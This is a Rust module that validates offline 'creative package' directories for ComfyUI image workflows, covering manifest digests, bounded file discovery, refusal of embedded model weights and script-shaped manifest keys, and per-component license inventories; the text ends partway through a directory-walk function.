//! Reusable creative packages for a clean agent consumer
//! (SAI-240, key M11 of Media 2026-12-23 v2).
//!
//! A *creative package* is a small committed directory
//! (`examples/creative-package/`) carrying everything a new
//! agent needs to make a first preview without inventing
//! any of it, and nothing it must not carry: a typed
//! manifest (`saiakera.creative-package.v1`), the executable
//! SAI-231 recipe descriptor, the SAI-229 blueprint of the
//! same graph, the SAI-235 creative model lock (by digest
//! reference only), one typed preview request, and a guide.
//! The recipe and the instructions stay separate (AC2): the
//! recipe file is pure SAI-231 data the job contract
//! executes; the prose a human or agent reads lives in
//! `GUIDE.md`, digest-bound by the manifest but never
//! parsed as instructions by the loader.
//!
//! **No registry, bounded discovery (AC2/AC4).** There is
//! no package registry service and no new tracker: a
//! consumer discovers a package by walking one directory
//! under hard bounds ([`discover_package_dir`]: at most
//! [`MAX_PACKAGE_FILES`] entries, inventoried files only),
//! exactly the bounded-read pattern the catalog door
//! (SAI-227) already uses against an endpoint. Copying the
//! directory to a fresh temp dir is the whole install of
//! the *data*; runtime provisioning is a different act
//! with different authority (below).
//!
//! **Offline authorship, honest runtime absence (AC3).**
//! Loading and validating a package touches no network,
//! no tool and no server: [`validate_package_dir`] and
//! [`compile_package_preview`] are pure reads of the
//! inventoried files plus the existing SAI-231 snapshot-less
//! compilation. When no runtime was probed they say so as
//! data (`not_observed` / `not_run`), never as a fabricated
//! success, and validation still succeeds because
//! authorship is offline by design. Model bytes are never
//! in the package: the model lock names the checkpoint by
//! Blake3 digest and size (the SAI-232 minimal pin), and
//! the loader refuses embedded assets outright — model
//! file extensions, oversized files, undeclared entries,
//! subdirectories, symlinks or escaping paths
//! ([`COMFY_PACKAGE_EMBEDDED_ASSET`]).
//!
//! **Installation only through typed plans (AC5).** The
//! manifest names its runtime requirements and its
//! dependency-lock references, and the only channels it
//! may name are the existing typed ones: the SAI-232
//! install plan (`media install plan|apply`, P02) and the
//! SAI-230 runtime lock (`media deps lock`, P03). Any
//! script/command-shaped field in the manifest is refused
//! ([`COMFY_PACKAGE_SCRIPT_FORBIDDEN`]) before the typed
//! parse even runs; there is no hook, shell string or
//! arbitrary command anywhere in this module, and the SDK
//! gains no execution path from a package — a consumer
//! drives the same `media install` / `media deps` /
//! `media recipe` CLI verbs it already drives by hand.
//! The shipped runtime-lock reference is honestly
//! *unpinned* (both digests empty, the SAI-235 spelling):
//! capturing a real aggregate lock needs upstream `uv`
//! resolution on the consumer's platform (SAI-230), which
//! offline authorship neither invents nor simulates. The
//! creative-profile lock reference, by contrast, is
//! pinned and re-derived from the model-lock manifest.
//!
//! **Licenses per component (AC5).** Every component the
//! manifest or the model lock declares — recipe, blueprint,
//! guide, preview request, model lock itself, each pinned
//! model, node pack and Python requirement, and the
//! runtime-lock reference — must carry exactly one license
//! inventory entry with an explicit redistribution
//! decision (`redistributable`, `reference_only`,
//! `not_redistributable`). `reference_only` is the honest
//! spelling for bytes the package does not carry: the
//! checkpoint is obtained by the consumer through the
//! SAI-233 store under its own license acceptance, and the
//! native runtime lock stays with its capturer. An
//! `unknown` license spelling is data (SAI-230/235
//! precedent), never upgraded by guessing.

use std::collections::BTreeSet;
use std::fs;
use std::path::{Component, Path, PathBuf};

use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::jobs::JobError;
use crate::media_comfy::{
    ComfyBlueprint, ComfyCatalogSnapshot, blake3_hex, canonical_json, import_api_prompt,
};
use crate::media_models::{CreativeModelProfile, parse_creative_profile};
use crate::media_recipe::{
    ComfyRecipePlan, ComfyRecipeRequest, MediaRecipeDescriptor, MediaRecipeReadiness,
    compile_recipe_plan, describe_recipe,
};

/// Schema of the typed creative-package manifest.
pub const CREATIVE_PACKAGE_SCHEMA: &str = "saiakera.creative-package.v1";
/// Schema of the offline validation report.
pub const PACKAGE_VALIDATION_SCHEMA: &str = "saiakera.creative-package-validation.v1";
/// Schema of the bounded discovery summary.
pub const PACKAGE_DISCOVERY_SCHEMA: &str = "saiakera.creative-package-discovery.v1";
/// Schema of the offline preview report (compiled plan,
/// no execution).
pub const PACKAGE_PREVIEW_SCHEMA: &str = "saiakera.creative-package-preview.v1";
/// The one manifest filename a package directory carries.
pub const PACKAGE_MANIFEST_FILE: &str = "manifest.json";
/// Stable code: the package (manifest, references, license
/// inventory or bindings) is malformed as data.
pub const COMFY_PACKAGE_INVALID: &str = "comfy_package_invalid_request";
/// Stable code: a digest (file bytes, workflow, source,
/// profile or manifest binding) does not re-derive.
pub const COMFY_PACKAGE_DIGEST_MISMATCH: &str = "comfy_package_digest_mismatch";
/// Stable code: the directory embeds assets or carries
/// entries outside the manifest inventory (model bytes,
/// oversized or undeclared files, subdirectories,
/// symlinks, escaping paths). Nothing was loaded.
pub const COMFY_PACKAGE_EMBEDDED_ASSET: &str = "comfy_package_embedded_asset";
/// Stable code: the manifest carries a script/command
/// shaped field. Installation runs only through the
/// typed SAI-232 install plan and SAI-230 runtime lock.
pub const COMFY_PACKAGE_SCRIPT_FORBIDDEN: &str = "comfy_package_script_forbidden";
/// Stable code: the package directory or a referenced
/// file does not exist.
pub const COMFY_PACKAGE_NOT_FOUND: &str = "comfy_package_not_found";
/// Maximum entries (files, counted bounded) in one package
/// directory during discovery/validation.
pub const MAX_PACKAGE_FILES: usize = 32;
/// Maximum bytes of any single inventoried package file.
pub const MAX_PACKAGE_FILE_BYTES: u64 = 1024 * 1024;
/// Maximum manifest bytes accepted.
pub const MAX_PACKAGE_MANIFEST_BYTES: u64 = 512 * 1024;
/// Maximum license-inventory entries in one manifest.
pub const MAX_PACKAGE_LICENSES: usize = 128;
/// Maximum dependency-lock references in one manifest.
pub const MAX_PACKAGE_LOCK_REFS: usize = 16;
/// The typed install channel naming the SAI-232 plan route.
pub const PACKAGE_INSTALL_CHANNEL_PLAN: &str = "install_plan_sai232";
/// The typed install channel naming the SAI-230 runtime
/// lock route.
pub const PACKAGE_INSTALL_CHANNEL_LOCK: &str = "runtime_lock_sai230";
/// Dependency-lock reference kind for the SAI-230 aggregate
/// runtime lock.
pub const PACKAGE_LOCK_KIND_RUNTIME: &str = "runtime_lock_sai230";
/// Dependency-lock reference kind for the SAI-235 creative
/// profile (the model lock inside the package).
pub const PACKAGE_LOCK_KIND_PROFILE: &str = "creative_profile_sai235";
/// Redistribution decision: the component's bytes ship in
/// the package itself.
pub const REDISTRIBUTION_IN_PACKAGE: &str = "redistributable";
/// Redistribution decision: bytes are referenced by digest
/// and obtained by the consumer under their own terms;
/// nothing ships.
pub const REDISTRIBUTION_REFERENCE_ONLY: &str = "reference_only";
/// Redistribution decision: the component must not be
/// redistributed at all.
pub const REDISTRIBUTION_NEVER: &str = "not_redistributable";

/// Manifest keys that make a package an installer instead
/// of data. Matched case-insensitively at any depth of the
/// raw manifest document, before the typed parse: naming
/// one refuses the whole package, whatever its value.
const FORBIDDEN_MANIFEST_KEYS: [&str; 12] = [
    "script",
    "scripts",
    "command",
    "commands",
    "install_script",
    "install_command",
    "preinstall",
    "postinstall",
    "shell",
    "exec",
    "run_script",
    "hook",
];

/// File-name suffixes that mark embedded model/asset bytes.
/// The package carries references (digests), never weights.
const EMBEDDED_ASSET_SUFFIXES: [&str; 9] = [
    ".safetensors",
    ".ckpt",
    ".gguf",
    ".pt",
    ".pth",
    ".bin",
    ".onnx",
    ".dill",
    ".pkl",
];

fn pkg_err(code: &'static str, message: impl Into<String>, path: Option<&str>) -> JobError {
    JobError {
        code,
        message: message.into(),
        path: path.map(str::to_string),
    }
}

fn invalid(message: impl Into<String>, path: Option<&str>) -> JobError {
    pkg_err(COMFY_PACKAGE_INVALID, message, path)
}

fn valid_blake3_hex(text: &str) -> bool {
    text.len() == 64
        && text
            .chars()
            .all(|c| c.is_ascii_hexdigit() && !c.is_ascii_uppercase())
}

/// One inventoried package file: a plain filename inside
/// the package directory (never a path) and the Blake3 of
/// its exact bytes.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageFileRef {
    /// Plain filename component inside the package dir.
    pub file: String,
    /// Blake3 (64 lowercase hex) of the exact file bytes.
    pub blake3: String,
}

/// Runtime requirements the manifest declares: the
/// capability the recipe parameterizes, the minimal-profile
/// runtime identities (SAI-232 pins), and the only install
/// channels allowed to provision it — both typed plan
/// routes, never a script.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageRuntimeRequirements {
    /// Capability the package executes over
    /// (`comfy-image-v1`); distinct from the recipe id.
    pub capability: String,
    /// Declared ComfyUI version of the minimal profile
    /// (`0.49.3`), or `unknown` when unpinned.
    pub comfyui_version: String,
    /// Pinned comfy-cli version the install plan drives.
    pub comfy_cli_pinned: String,
    /// Declared Python series resolved inside the private
    /// install stage (`3.12`).
    pub python_series: String,
    /// Typed install channels, a nonempty subset of
    /// [`PACKAGE_INSTALL_CHANNEL_PLAN`] and
    /// [`PACKAGE_INSTALL_CHANNEL_LOCK`]. Any other spelling
    /// (a script route above all) refuses the package.
    pub install_channels: Vec<String>,
}

/// One dependency-lock reference beside the manifest: the
/// exact aggregate-lock identity (SAI-230) or creative
/// profile identity (SAI-235) a consumer must capture or
/// match before trusting execution. Both digests empty is
/// the honest *unpinned* spelling (SAI-235): reported as
/// not captured, never upgraded to a guessed lock.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageLockRef {
    /// [`PACKAGE_LOCK_KIND_RUNTIME`] or
    /// [`PACKAGE_LOCK_KIND_PROFILE`].
    pub kind: String,
    /// Published lock schema the digest names.
    pub schema: String,
    /// Aggregate lock digest (SAI-230) or profile digest
    /// (SAI-235); empty only when unpinned.
    pub lock_digest: String,
    /// Native `uv.lock` Blake3 the aggregate references;
    /// empty exactly when `lock_digest` is empty (SAI-235
    /// both-or-neither rule, for the runtime kind).
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub native_lock_digest_blake3: String,
    /// Platform identity the lock was captured for, or
    /// `unknown`.
    pub platform: String,
    /// Python identity or `requires-python` expression,
    /// or `unknown`.
    pub python: String,
    /// Torch identity, or `unknown`.
    pub torch: String,
}

/// One license-inventory entry: the component it covers,
/// the license spelled exactly (an honest `unknown` stays
/// `unknown`), and the redistribution decision for the
/// component's bytes.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageLicenseEntry {
    /// Component identity: `recipe`, `blueprint`, `guide`,
    /// `preview_request`, `model_lock`, `runtime_lock`,
    /// `model:<filename>`, `node_pack:<pack>` or
    /// `python:<requirement>`.
    pub component: String,
    /// License spelling for the component.
    pub license: String,
    /// [`REDISTRIBUTION_IN_PACKAGE`],
    /// [`REDISTRIBUTION_REFERENCE_ONLY`] or
    /// [`REDISTRIBUTION_NEVER`].
    pub redistribution: String,
}

/// The typed creative-package manifest: recipe, blueprint,
/// model-lock, preview-request and guide references with
/// their digests, runtime requirements, dependency-lock
/// references and the per-component license inventory.
/// Serializing and re-reading changes nothing (round-trip).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct CreativePackageManifest {
    /// Manifest schema (`saiakera.creative-package.v1`).
    pub schema: String,
    /// Package identity (plain slug, no separators).
    pub package_id: String,
    /// Package version; another version is another package.
    pub package_version: String,
    /// One-line English summary of what the package makes.
    pub summary: String,
    /// Recipe identity the package ships (SAI-231).
    pub recipe_id: String,
    /// Recipe version the package ships.
    pub recipe_version: String,
    /// Capability the recipe parameterizes, named apart
    /// from the recipe identity.
    pub capability: String,
    /// Blake3 of the recipe descriptor's canonical
    /// template (`workflow_digest` inside `recipe.json`).
    pub recipe_workflow_digest: String,
    /// The executable recipe file (SAI-231 descriptor).
    pub recipe_file: PackageFileRef,
    /// The SAI-229 blueprint file of the same graph.
    pub blueprint_file: PackageFileRef,
    /// Blueprint compiled-prompt digest
    /// (`workflow_digest` inside `blueprint.json`).
    pub blueprint_workflow_digest: String,
    /// Blueprint verbatim-source digest (`source_digest`
    /// inside `blueprint.json`).
    pub blueprint_source_digest: String,
    /// The model-lock file (SAI-235 creative profile) —
    /// references by digest, embeds no model bytes.
    pub model_lock_file: PackageFileRef,
    /// Canonical profile digest of the model lock.
    pub model_profile_digest: String,
    /// The typed preview request an example consumer
    /// compiles first (SAI-231 authoring request).
    pub preview_request_file: PackageFileRef,
    /// The guide: human/agent instructions, separate from
    /// the executable recipe by construction.
    pub guide_file: PackageFileRef,
    /// Declared runtime requirements and install channels.
    pub runtime_requirements: PackageRuntimeRequirements,
    /// Dependency-lock references (SAI-230 runtime lock and
    /// SAI-235 profile), each pinned or honestly unpinned.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub lock_refs: Vec<PackageLockRef>,
    /// License inventory with redistribution decisions;
    /// must cover every declared component exactly once.
    pub licenses: Vec<PackageLicenseEntry>,
}

fn plain_package_filename(file: &str) -> bool {
    !file.is_empty()
        && file.len() <= 128
        && Path::new(file).components().count() == 1
        && matches!(
            Path::new(file).components().next(),
            Some(Component::Normal(_))
        )
        && !file
            .chars()
            .any(|c| c.is_control() || c == '/' || c == '\\')
}

fn check_file_ref(label: &str, reference: &PackageFileRef) -> Result<(), JobError> {
    if !plain_package_filename(&reference.file) {
        return Err(pkg_err(
            COMFY_PACKAGE_EMBEDDED_ASSET,
            format!(
                "package {label} file `{}` is not a plain filename inside the package directory; escaping paths are refused",
                reference.file
            ),
            Some(label),
        ));
    }
    if !valid_blake3_hex(&reference.blake3) {
        return Err(invalid(
            format!(
                "package {label} digest `{}` is not 64 lowercase hex chars",
                reference.blake3
            ),
            Some(label),
        ));
    }
    Ok(())
}

impl CreativePackageManifest {
    /// Validates the manifest as data: published schema,
    /// plain identity, plain inventoried filenames with
    /// well-formed digests, typed runtime requirements
    /// (capability match, install channels within the
    /// typed set), coherent lock references, and license
    /// entries with known redistribution decisions. File
    /// bytes, cross-file bindings and full license coverage
    /// are directory-level checks
    /// ([`validate_package_dir`]).
    ///
    /// # Errors
    /// [`COMFY_PACKAGE_INVALID`] for malformed data;
    /// [`COMFY_PACKAGE_EMBEDDED_ASSET`] for an escaping
    /// file reference.
    pub fn validate(&self) -> Result<(), JobError> {
        if self.schema != CREATIVE_PACKAGE_SCHEMA {
            return Err(invalid(
                format!(
                    "package schema `{}` is not {CREATIVE_PACKAGE_SCHEMA}",
                    self.schema
                ),
                Some("schema"),
            ));
        }
        for (label, value) in [
            ("package_id", self.package_id.as_str()),
            ("package_version", self.package_version.as_str()),
            ("recipe_id", self.recipe_id.as_str()),
            ("recipe_version", self.recipe_version.as_str()),
            ("capability", self.capability.as_str()),
        ] {
            if value.trim().is_empty() || value.chars().count() > 128 {
                return Err(invalid(
                    format!("package {label} must be 1..=128 chars and never blank"),
                    Some(label),
                ));
            }
        }
        if self.package_id.contains('/')
            || self.package_id.contains('\\')
            || self.package_id.chars().any(char::is_control)
        {
            return Err(invalid(
                "package_id is a plain slug without separators or control characters",
                Some("package_id"),
            ));
        }
        if !valid_blake3_hex(&self.recipe_workflow_digest)
            || !valid_blake3_hex(&self.blueprint_workflow_digest)
            || !valid_blake3_hex(&self.blueprint_source_digest)
            || !valid_blake3_hex(&self.model_profile_digest)
        {
            return Err(invalid(
                "recipe, blueprint and model-profile digests must be 64 lowercase hex chars",
                Some("recipe_workflow_digest"),
            ));
        }
        check_file_ref("recipe_file", &self.recipe_file)?;
        check_file_ref("blueprint_file", &self.blueprint_file)?;
        check_file_ref("model_lock_file", &self.model_lock_file)?;
        check_file_ref("preview_request_file", &self.preview_request_file)?;
        check_file_ref("guide_file", &self.guide_file)?;
        let mut inventoried: BTreeSet<&str> = BTreeSet::new();
        for reference in [
            &self.recipe_file,
            &self.blueprint_file,
            &self.model_lock_file,
            &self.preview_request_file,
            &self.guide_file,
        ] {
            if reference.file == PACKAGE_MANIFEST_FILE
                || !inventoried.insert(reference.file.as_str())
            {
                return Err(invalid(
                    format!(
                        "package file `{}` is inventoried twice or names the manifest itself",
                        reference.file
                    ),
                    Some("recipe_file"),
                ));
            }
        }
        let runtime = &self.runtime_requirements;
        if runtime.capability != self.capability {
            return Err(invalid(
                "runtime_requirements capability must name the same capability as the package",
                Some("runtime_requirements.capability"),
            ));
        }
        for (label, value) in [
            ("comfyui_version", runtime.comfyui_version.as_str()),
            ("comfy_cli_pinned", runtime.comfy_cli_pinned.as_str()),
            ("python_series", runtime.python_series.as_str()),
        ] {
            if value.trim().is_empty() || value.chars().count() > 64 {
                return Err(invalid(
                    format!("runtime requirement {label} must be 1..=64 chars and never blank"),
                    Some("runtime_requirements"),
                ));
            }
        }
        if runtime.install_channels.is_empty()
            || runtime.install_channels.len() > 2
            || runtime.install_channels.iter().any(|channel| {
                channel != PACKAGE_INSTALL_CHANNEL_PLAN && channel != PACKAGE_INSTALL_CHANNEL_LOCK
            })
            || BTreeSet::from_iter(runtime.install_channels.iter().map(String::as_str)).len()
                != runtime.install_channels.len()
        {
            return Err(invalid(
                "install_channels must be a nonempty duplicate-free subset of the typed SAI-232 install-plan and SAI-230 runtime-lock channels; no script channel exists",
                Some("runtime_requirements.install_channels"),
            ));
        }
        if self.lock_refs.len() > MAX_PACKAGE_LOCK_REFS {
            return Err(invalid(
                format!("a package declares at most {MAX_PACKAGE_LOCK_REFS} lock references"),
                Some("lock_refs"),
            ));
        }
        let mut kinds: BTreeSet<&str> = BTreeSet::new();
        for lock_ref in &self.lock_refs {
            let expected_schema = match lock_ref.kind.as_str() {
                PACKAGE_LOCK_KIND_RUNTIME => crate::media_deps::COMFY_RUNTIME_LOCK_SCHEMA,
                PACKAGE_LOCK_KIND_PROFILE => crate::media_models::MODEL_CREATIVE_PROFILE_SCHEMA,
                other => {
                    return Err(invalid(
                        format!(
                            "lock reference kind `{other}` is not a typed SAI-230/SAI-235 lock kind"
                        ),
                        Some("lock_refs.kind"),
                    ));
                }
            };
            if lock_ref.schema != expected_schema {
                return Err(invalid(
                    format!(
                        "lock reference kind `{}` must name schema {expected_schema}",
                        lock_ref.kind
                    ),
                    Some("lock_refs.schema"),
                ));
            }
            if !kinds.insert(lock_ref.kind.as_str()) {
                return Err(invalid(
                    format!("lock reference kind `{}` appears twice", lock_ref.kind),
                    Some("lock_refs.kind"),
                ));
            }
            match lock_ref.kind.as_str() {
                PACKAGE_LOCK_KIND_RUNTIME => {
                    if lock_ref.lock_digest.is_empty()
                        != lock_ref.native_lock_digest_blake3.is_empty()
                    {
                        return Err(invalid(
                            "a runtime-lock reference pins both digests or neither; a half-pinned lock is not an identity",
                            Some("lock_refs.lock_digest"),
                        ));
                    }
                    if lock_ref.is_pinned_runtime()
                        && (!valid_blake3_hex(&lock_ref.lock_digest)
                            || !valid_blake3_hex(&lock_ref.native_lock_digest_blake3))
                    {
                        return Err(invalid(
                            "pinned runtime-lock digests must be 64 lowercase hex chars",
                            Some("lock_refs.lock_digest"),
                        ));
                    }
                }
                _ => {
                    if !valid_blake3_hex(&lock_ref.lock_digest) {
                        return Err(invalid(
                            "the creative-profile lock reference must pin the model-lock profile digest (64 lowercase hex)",
                            Some("lock_refs.lock_digest"),
                        ));
                    }
                    if !lock_ref.native_lock_digest_blake3.is_empty()
                        && !valid_blake3_hex(&lock_ref.native_lock_digest_blake3)
                    {
                        return Err(invalid(
                            "a pinned native-lock digest must be 64 lowercase hex chars",
                            Some("lock_refs.native_lock_digest_blake3"),
                        ));
                    }
                }
            }
            for (label, value) in [
                ("platform", lock_ref.platform.as_str()),
                ("python", lock_ref.python.as_str()),
                ("torch", lock_ref.torch.as_str()),
            ] {
                if value.trim().is_empty() || value.chars().count() > 128 {
                    return Err(invalid(
                        format!(
                            "lock reference {label} must be 1..=128 chars; spell `unknown` when unobserved"
                        ),
                        Some("lock_refs"),
                    ));
                }
            }
        }
        if self.licenses.is_empty() || self.licenses.len() > MAX_PACKAGE_LICENSES {
            return Err(invalid(
                format!("the license inventory holds 1..={MAX_PACKAGE_LICENSES} entries"),
                Some("licenses"),
            ));
        }
        let mut components: BTreeSet<&str> = BTreeSet::new();
        for entry in &self.licenses {
            if entry.component.trim().is_empty() || entry.component.chars().count() > 256 {
                return Err(invalid(
                    "a license entry component must be 1..=256 chars and never blank",
                    Some("licenses.component"),
                ));
            }
            if entry.license.trim().is_empty() || entry.license.chars().count() > 256 {
                return Err(invalid(
                    format!(
                        "component `{}` needs a license spelling (`unknown` stays allowed, blank never)",
                        entry.component
                    ),
                    Some("licenses.license"),
                ));
            }
            if !matches!(
                entry.redistribution.as_str(),
                REDISTRIBUTION_IN_PACKAGE | REDISTRIBUTION_REFERENCE_ONLY | REDISTRIBUTION_NEVER
            ) {
                return Err(invalid(
                    format!(
                        "component `{}` redistribution `{}` is not a declared decision",
                        entry.component, entry.redistribution
                    ),
                    Some("licenses.redistribution"),
                ));
            }
            if !components.insert(entry.component.as_str()) {
                return Err(invalid(
                    format!(
                        "component `{}` carries two license entries; exactly one decision each",
                        entry.component
                    ),
                    Some("licenses.component"),
                ));
            }
        }
        Ok(())
    }

    /// Blake3 of the canonical manifest document: what a
    /// validation report binds this exact manifest by.
    pub fn manifest_digest(&self) -> String {
        let value = serde_json::to_value(self).unwrap_or(Value::Null);
        blake3_hex(canonical_json(&value).as_bytes())
    }
}

impl PackageLockRef {
    fn is_pinned_runtime(&self) -> bool {
        !self.lock_digest.is_empty()
    }
}

/// Recursive forbidden-key scan over the raw manifest:
/// any script/command-shaped key at any depth refuses the
/// package before the typed parse, so a renamed installer
/// cannot ride in as an unknown field either.
fn refuse_script_keys(value: &Value, path: &str) -> Result<(), JobError> {
    match value {
        Value::Object(map) => {
            for (key, child) in map {
                if FORBIDDEN_MANIFEST_KEYS
                    .iter()
                    .any(|forbidden| key.eq_ignore_ascii_case(forbidden))
                {
                    return Err(pkg_err(
                        COMFY_PACKAGE_SCRIPT_FORBIDDEN,
                        format!(
                            "manifest key `{key}` at {path} names a script/command route; packages install only through the typed SAI-232 install plan and SAI-230 runtime lock, never scripts from the SDK"
                        ),
                        Some("manifest"),
                    ));
                }
                refuse_script_keys(child, &format!("{path}.{key}"))?;
            }
        }
        Value::Array(items) => {
            for (index, child) in items.iter().enumerate() {
                refuse_script_keys(child, &format!("{path}[{index}]"))?;
            }
        }
        _ => {}
    }
    Ok(())
}

/// Parses one manifest from bytes: size-bounded, script
/// keys refused on the raw document, strict typed fields,
/// then full validation. Parsing never touches the
/// filesystem, the network or any tool.
///
/// # Errors
/// [`COMFY_PACKAGE_SCRIPT_FORBIDDEN`] for a script-shaped
/// key; [`COMFY_PACKAGE_INVALID`] for unparseable or
/// malformed data.
pub fn parse_package_manifest(bytes: &[u8]) -> Result<CreativePackageManifest, JobError> {
    if bytes.len() as u64 > MAX_PACKAGE_MANIFEST_BYTES {
        return Err(invalid(
            "the package manifest is oversized",
            Some("manifest"),
        ));
    }
    let raw: Value = serde_json::from_slice(bytes).map_err(|e| {
        invalid(
            format!("the package manifest does not parse: {e}"),
            Some("manifest"),
        )
    })?;
    refuse_script_keys(&raw, "manifest")?;
    let manifest: CreativePackageManifest = serde_json::from_value(raw).map_err(|e| {
        invalid(
            format!("the package manifest does not decode: {e}"),
            Some("manifest"),
        )
    })?;
    manifest.validate()?;
    Ok(manifest)
}

/// One named validation check with its exact outcome.
/// A report is produced only when every check passes;
/// failures are structured errors, never a partial pass.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageCheck {
    /// Check identity (`recipe_digest`, `licenses`, …).
    pub name: String,
    /// `\"pass\"` in every report this build emits.
    pub status: String,
    /// One-line measured attribution.
    pub detail: String,
}

/// Runtime assessment, honest by construction: offline
/// validation probes no server, so the status is
/// `not_observed` and the detail names the typed routes a
/// consumer uses to provision and verify one.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageRuntimeAssessment {
    /// `\"not_observed\"` (nothing was probed) — never
    /// upgraded to available/ready from package data.
    pub status: String,
    /// One-line attribution naming the provision routes.
    pub detail: String,
    /// Typed install channels the manifest declares.
    pub install_channels: Vec<String>,
}

/// Offline validation outcome: package identity bound by
/// the canonical manifest digest, every inventoried file
/// re-hashed, cross-file bindings checked, license
/// coverage complete, no embedded assets, and the runtime
/// explicitly not observed.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageValidationReport {
    /// Report schema (`saiakera.creative-package-validation.v1`).
    pub schema: String,
    /// Package identity that validated.
    pub package_id: String,
    /// Package version that validated.
    pub package_version: String,
    /// Canonical manifest digest ([`CreativePackageManifest::manifest_digest`]).
    pub manifest_digest: String,
    /// `\"valid\"` — the only status a returned report carries.
    pub status: String,
    /// Inventoried files whose bytes were re-hashed.
    pub files_verified: usize,
    /// Every named check, in deterministic order.
    pub checks: Vec<PackageCheck>,
    /// True: every component carries one license entry.
    pub licenses_complete: bool,
    /// True: the directory walk found no embedded assets.
    pub embeds_no_assets: bool,
    /// Honest runtime assessment (never probed offline).
    pub runtime: PackageRuntimeAssessment,
}

/// Bounded discovery summary: the inventoried filenames in
/// one package directory, without reading file contents
/// beyond the manifest name check. This is the whole
/// "registry": a directory a consumer can copy.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackageDiscovery {
    /// Summary schema (`saiakera.creative-package-discovery.v1`).
    pub schema: String,
    /// Sorted plain filenames found, manifest included.
    pub files: Vec<String>,
    /// Whether `manifest.json` is among them.
    pub manifest_present: bool,
    /// Sum of inventoried file sizes in bytes.
    pub total_bytes: u64,
}

/// A package directory read, parsed and bound: manifest,
/// recipe, blueprint, model lock, preview request and the
/// validation report that ties their digests together.
#[derive(Clone, Debug)]
pub struct LoadedPackage {
    /// Typed manifest as committed.
    pub manifest: CreativePackageManifest,
    /// Executable recipe descriptor (SAI-231).
    pub recipe: MediaRecipeDescriptor,
    /// Blueprint of the same graph (SAI-229).
    pub blueprint: ComfyBlueprint,
    /// Creative model lock (SAI-235), digest reference only.
    pub profile: CreativeModelProfile,
    /// Typed preview authoring request (SAI-231).
    pub preview_request: ComfyRecipeRequest,
    /// Offline validation outcome for this exact directory.
    pub validation: PackageValidationReport,
}

/// Offline preview outcome: the package validated, its
/// preview request compiled through SAI-231 into a
/// declarative plan, readiness assessed against the
/// caller's snapshot (or honestly `unknown` without one).
/// Nothing was executed, submitted or probed: execution
/// stays the job-contract leg (`media recipe run`, or a
/// fake backend a test labels MOCK).
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct PackagePreviewReport {
    /// Report schema (`saiakera.creative-package-preview.v1`).
    pub schema: String,
    /// Package identity that produced the preview.
    pub package_id: String,
    /// Package version that produced the preview.
    pub package_version: String,
    /// Validation outcome bound into this preview.
    pub validation: PackageValidationReport,
    /// Compiled declarative plan from the preview request.
    pub plan: ComfyRecipePlan,
    /// Separated readiness under the caller's observation.
    pub readiness: MediaRecipeReadiness,
    /// Catalog revision readiness was judged under; empty
    /// when snapshot-less.
    pub catalog_revision: String,
    /// Honest runtime assessment (never probed here).
    pub runtime: PackageRuntimeAssessment,
    /// `\"not_run\"`: preview compiles, it does not execute.
    pub execution: String,
}

fn runtime_assessment(manifest: &CreativePackageManifest) -> PackageRuntimeAssessment {
    PackageRuntimeAssessment {
        status: "not_observed".to_string(),
        detail: "no ComfyUI runtime was probed: package validation and preview are offline; provision with the typed install plan (SAI-232, `media install plan`) and capture the runtime lock (SAI-230, `media deps lock`) before executing against a real endpoint".to_string(),
        install_channels: manifest.runtime_requirements.install_channels.clone(),
    }
}

/// One directory entry found by the bounded walk.
struct DirEntry {
    name: String,
    path: PathBuf,
    bytes: u64,
}

/// Bounded directory walk: at most [`MAX_PACKAGE_FILES`]
/// entries, regular files only (symlinks, directories and
/// exotic entries refuse as embedded/undeclared), each at
/// most [`MAX_PACKAGE_FILE_BYTES`]. Returns entries sorted
/// by filename. Reads no file contents.
fn walk_package_dir(dir: &Path) -> Result<Vec<DirEntry>, JobError> {
    let read = fs::read_dir(dir).map_err(|e| {
        pkg_err(
            COMFY_PACKAGE_NOT_FOUND,
            format!("package directory `{}` cannot be read: {e}", dir.display()),
            Some("package_dir"),
        )
    })?;
    let mut entries: Vec<DirEntry> = Vec::new();
    for entry in read {
        let entry = entry.map_err(|e| {
            invalid(
                format!("package directory entry cannot be read: {e}"),
                Some("package_dir"),
            )
        })?;
        if entries.len() >= MAX_PACKAGE_FILES {
            return Err(pkg_err(
                COMFY_PACKAGE_EMBEDDED_ASSET,
                format!(
                    "package directory exceeds the {MAX_PACKAGE_FILES}-entry discovery bound; refusing unbounded content"
                ),
                Some("package_dir"),
            ));
        }
        let path = entry.path();
        let metadata = fs::symlink_metadata(&path).map_err(|e| {
            invalid(
                format!(
                    "package entry `{}` cannot be inspected: {e}",
                    path.display()
                ),
                Some("package_dir"),
            )
        })?;
        let file_type = metadata.file_type();
        let name = entry.file_name().to_string_lossy().into_owned();
        if file_type.is_symlink() || !file_type.is_file() {
            return Err(pkg_err(
                COMFY_PACKAGE_EMBEDDED_ASSET,
                format!(
                    "package entry `{name}` is not a plain regular file; subdirectories and symlinks are outside the inventory"
                ),
                Some("package_dir"),
            ));
        }
        if metadata.len() > MAX_PACKAGE_FILE_BYTES {
            return Err(pkg_err(
                COMFY_PACKAGE_EMBEDDED_ASSET,
                format!(
